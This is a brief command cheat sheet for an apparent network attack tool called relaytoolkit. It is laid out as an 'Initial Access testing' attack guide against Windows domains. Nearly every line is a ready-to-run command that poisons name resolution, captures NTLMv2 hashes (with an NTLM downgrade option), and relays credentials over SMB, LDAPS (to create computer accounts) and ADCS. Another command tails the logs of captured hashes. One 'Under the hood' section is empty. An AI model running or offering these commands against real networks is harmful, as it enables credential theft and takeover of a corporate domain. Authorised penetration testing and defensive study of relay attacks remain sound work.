MANUAL: https://github.com/nullenc0de/relaytoolkit

Tools:
* toolkit

Attack - Initial Access testing:
```bash
#Start with analyze mode to identify opportunities:
sudo python3 toolkit.py --auto --analyze -i eth0
#Run full auto sequence when ready:
sudo python3 toolkit.py --auto -i eth0 -dc 192.168.1.10 -d corp.local
#Monitor captured hashes in Responder logs:
tail -f /usr/share/responder/logs/SMB-NTLMv2-SSP-192.168.1.10.txt
```

Under the hood:
```bash

```


Commands:

Auto mode
```bash
# Full automatic testing
sudo python3 toolkit.py --auto \
    -i eth0 \
    -dc 192.168.1.10 \
    -d corp.local \
    --target-range 192.168.1.0/24

# Analysis mode only (no poisoning)
sudo python3 toolkit.py --auto --analyze -i eth0
```

Basic collection
```bash
# Start hash collection
sudo python3 toolkit.py -i eth0

# With NTLM downgrade
sudo python3 toolkit.py -i eth0 -c 1122334455667788
```

SMB Relay
```bash
# SMB relay with SOCKS
sudo python3 toolkit.py -i eth0 --relay --relay-type smb --socks

# LDAPS relay for computer account creation
sudo python3 toolkit.py -i eth0 --relay --relay-type ldaps --dc-ip 192.168.1.10

# ADCS relay
sudo python3 toolkit.py -i eth0 --relay --relay-type adcs --dc-ip 192.168.1.10
```